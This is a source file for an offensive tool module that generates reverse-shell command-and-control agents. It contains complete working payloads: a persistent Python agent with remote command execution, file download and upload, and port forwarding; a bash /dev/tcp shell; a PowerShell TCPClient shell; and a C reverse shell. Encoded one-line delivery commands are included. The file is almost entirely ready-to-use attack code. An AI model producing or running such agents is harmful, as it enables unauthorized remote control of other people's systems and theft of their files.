# Wanda — personal hacking console
# Created by Saintpeters11 (@Saintp304)
# github.com/saintp304/wanda  ·  © 2026
# MIT license — keep this credit in all copies or derivatives

# modules/post_agent_builder.py — NEW FILE. Builds reverse-shell agents (bash/python/C).
import os
import base64
import json
from core.colors import C, module, info, found, warn, err, success, divider

MODULE_INFO = {
    "name": "post_agent_builder",
    "category": "payload",
    "description": "Agent builder — persistent reverse agent with file transfer, port forward",
    "short_desc": "Build C2 agent",
    "author": "Saintpeters11 (@Saintp304)",
}
OPTIONS = {
    "LHOST": "127.0.0.1",
    "LPORT": "4444",
    "TYPE": "python",       # python | bash | c | powershell
    "ENCODE": "b64",        # raw | b64 | hex
    "LPORT_FILE": "9999",   # separate port for file transfer
    "REMOTE_PATH": "/tmp/agent",
}
REQUIRED = ["LHOST", "LPORT"]

PYTHON_AGENT = '''#!/usr/bin/env python3
# Wanda persistent agent — file transfer + port forward + exec
import socket, os, subprocess, struct, threading, time, json, base64, sys

LHOST = "{lhost}"
LPORT = {lport}
FILE_PORT = {file_port}
RECONNECT_DELAY = 30

def _send(sock, data):
    sock.sendall(struct.pack(">I", len(data)) + data)

def _recv(sock):
    hdr = sock.recv(4)
    if len(hdr) < 4:
        return None
    n = struct.unpack(">I", hdr)[0]
    if n > 50_000_000:
        return None
    data = b""
    while len(data) < n:
        c = sock.recv(min(4096, n - len(data)))
        if not c:
            return None
        data += c
    return data

def _exec(cmd):
    try:
        r = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=120)
        return {{"rc": r.returncode, "stdout": r.stdout[:50000], "stderr": r.stderr[:50000]}}
    except Exception as e:
        return {{"rc": -1, "error": str(e)}}

def _handle_file(sock, req):
    """Handle file transfer over the socket."""
    action = req.get("action", "")
    path = req.get("path", "")
    if action == "download":
        try:
            with open(path, "rb") as f:
                data = f.read(5_000_000)
            _send(sock, base64.b64encode(data))
        except Exception as e:
            _send(sock, f"ERR:{{e}}".encode())
    elif action == "upload":
        try:
            data = base64.b64decode(req.get("data", ""))
            with open(path, "wb") as f:
                f.write(data)
            _send(sock, b"OK")
        except Exception as e:
            _send(sock, f"ERR:{{e}}".encode())
    elif action == "list":
        try:
            items = []
            for entry in os.listdir(path or "/"):
                full = os.path.join(path or "/", entry)
                try:
                    st = os.stat(full)
                    items.append({{"name": entry, "size": st.st_size, "dir": os.path.isdir(full)}})
                except Exception:
                    items.append({{"name": entry, "dir": False}})
            _send(sock, json.dumps(items[:200]).encode())
        except Exception as e:
            _send(sock, f"ERR:{{e}}".encode())

def _handle_port_forward(sock, req):
    """Start local port forward via victim."""
    target_host = req.get("host", "127.0.0.1")
    target_port = int(req.get("port", 80))
    local_port = int(req.get("local_port", 0))
    # listen locally on a port, forward through this session
    def _accept():
        srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        srv.bind(("127.0.0.1", local_port))
        srv.listen(5)
        while True:
            try:
                client, addr = srv.accept()
                # relay via the socket
                _send(sock, json.dumps({{"action": "pf_connect", "host": target_host,
                                          "port": target_port, "local_port": local_port}}).encode())
                # simple relay
                while True:
                    data = client.recv(4096)
                    if not data:
                        break
                    _send(sock, b"PF:" + data)
            except Exception:
                break

    t = threading.Thread(target=_accept, daemon=True)
    t.start()
    _send(sock, b"PF_READY")

def _connect():
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(10)
        s.connect((LHOST, LPORT))
        _send(s, json.dumps({{"type": "hello", "hostname": socket.gethostname(),
                              "os": os.name, "user": os.getenv("USER") or os.getenv("USERNAME")}}).encode())
        return s
    except Exception:
        return None

def main():
    while True:
        s = _connect()
        if not s:
            time.sleep(RECONNECT_DELAY)
            continue
        try:
            while True:
                data = _recv(s)
                if not data:
                    break
                if data.startswith(b"PF:"):
                    continue
                try:
                    msg = json.loads(data)
                except Exception:
                    continue
                action = msg.get("action", "")
                if action == "exec":
                    out = _exec(msg.get("cmd", ""))
                    _send(s, json.dumps(out).encode())
                elif action in ("download", "upload", "list"):
                    _handle_file(s, msg)
                elif action == "pf":
                    _handle_port_forward(s, msg)
                elif action == "ping":
                    _send(s, b"pong")
                elif action == "exit":
                    _send(s, b"bye")
                    return
        except Exception:
            pass
        finally:
            try:
                s.close()
            except Exception:
                pass
        time.sleep(RECONNECT_DELAY)

if __name__ == "__main__":
    main()
'''

BASH_AGENT = '''#!/bin/bash
# Wanda bash agent — minimal reverse shell that reconnects
LHOST="{lhost}"
LPORT={lport}
while true; do
    bash -i >& /dev/tcp/$LHOST/$LPORT 0>&1
    sleep 30
done
'''

POWERSHELL_AGENT = '''# Wanda PowerShell agent
$LHOST = "{lhost}"
$LPORT = {lport}
while ($true) {{
    try {{
        $c = New-Object System.Net.Sockets.TCPClient($LHOST, $LPORT)
        $s = $c.GetStream()
        [byte[]]$b = 0..65535 | %%{{0}}
        while (($i = $s.Read($b,0,$b.Length)) -ne 0) {{
            $d = (New-Object System.Text.ASCIIEncoding).GetString($b,0,$i)
            $sb = (iex $d 2>&1 | Out-String)
            $sb2 = $sb + 'PS ' + (pwd).Path + '> '
            $sbt = ([text.encoding]::ASCII).GetBytes($sb2)
            $s.Write($sbt,0,$sbt.Length)
            $s.Flush()
        }}
        $c.Close()
    }} catch {{
        Start-Sleep -Seconds 30
    }}
}}
'''


def run(options, findings=None):
    lhost = options["LHOST"].strip()
    lport = str(options["LPORT"]).strip()
    agent_type = options.get("TYPE", "python").lower()
    encode = options.get("ENCODE", "b64").lower()
    file_port = options.get("LPORT_FILE", "9999")
    remote_path = options.get("REMOTE_PATH", "/tmp/agent")

    module("AGENT BUILDER")
    info(f"LHOST: {lhost}  LPORT: {lport}")
    info(f"Type: {agent_type}  |  Encode: {encode}")
    info(f"Remote path: {remote_path}")

    divider()

    if agent_type == "python":
        code = PYTHON_AGENT.format(lhost=lhost, lport=lport, file_port=file_port)
        info("=== PYTHON AGENT ===")
        divider()
        if encode == "b64":
            encoded = base64.b64encode(code.encode()).decode()
            info("deliver via: python3 -c 'import base64;exec(base64.b64decode(\"...\"))'")
            divider()
            print(f"{C.CYAN}{encoded}{C.RESET}")
        elif encode == "hex":
            print(f"{C.CYAN}{code.encode().hex()}{C.RESET}")
        else:
            print(f"{C.GREEN}{code}{C.RESET}")
        divider()
        info("save & run on target:")
        info(f"  echo '<code>' > {remote_path}")
        info(f"  python3 {remote_path} &")
        info(f"  (agent reconnects every 30s until listener is up)")

    elif agent_type == "bash":
        code = BASH_AGENT.format(lhost=lhost, lport=lport)
        divider()
        info("=== BASH AGENT ===")
        divider()
        print(f"{C.GREEN}{code}{C.RESET}")
        divider()
        info("one-liner delivery:")
        b64 = base64.b64encode(code.encode()).decode()
        print(f"{C.CYAN}echo '{b64}' | base64 -d | bash{C.RESET}")

    elif agent_type == "powershell":
        code = POWERSHELL_AGENT.format(lhost=lhost, lport=lport)
        divider()
        info("=== POWERSHELL AGENT ===")
        divider()
        print(f"{C.GREEN}{code}{C.RESET}")
        divider()
        b64 = base64.b64encode(code.encode("utf-16le")).decode()
        print(f"{C.CYAN}powershell -e {b64}{C.RESET}")

    elif agent_type == "c":
        info("=== C AGENT — minimal reverse shell ===")
        divider()
        code = f'''
#include <stdio.h>
#include <unistd.h>
#include <sys/socket.h>
#include <arpa/inet.h>

int main() {{
    int s = socket(AF_INET, SOCK_STREAM, 0);
    struct sockaddr_in a = {{0}};
    a.sin_family = AF_INET;
    a.sin_port = htons({lport});
    inet_pton(AF_INET, "{lhost}", &a.sin_addr);
    connect(s, (struct sockaddr*)&a, sizeof(a));
    dup2(s, 0); dup2(s, 1); dup2(s, 2);
    execl("/bin/sh", "sh", "-i", NULL);
}}
'''
        print(f"{C.GREEN}{code}{C.RESET}")
        info("compile: gcc -o agent agent.c && strip agent")

    else:
        err(f"unknown type: {agent_type}")
        info("available: python | bash | powershell | c")
        return

    divider()
    info("=== listener ===")
    info(f"quick listener_tcp 0.0.0.0 LPORT={lport}")
    info(f"or: quick session_c2 '' ACTION=connect LOCAL_PORT={lport}")

    if findings:
        findings.add_vuln({
            "type": "agent_built",
            "url": f"tcp://{lhost}:{lport}",
            "detail": f"{agent_type} agent built — {encode} encoded",
        }, severity="INFO")

    divider()
    success(f"agent built — type={agent_type}")
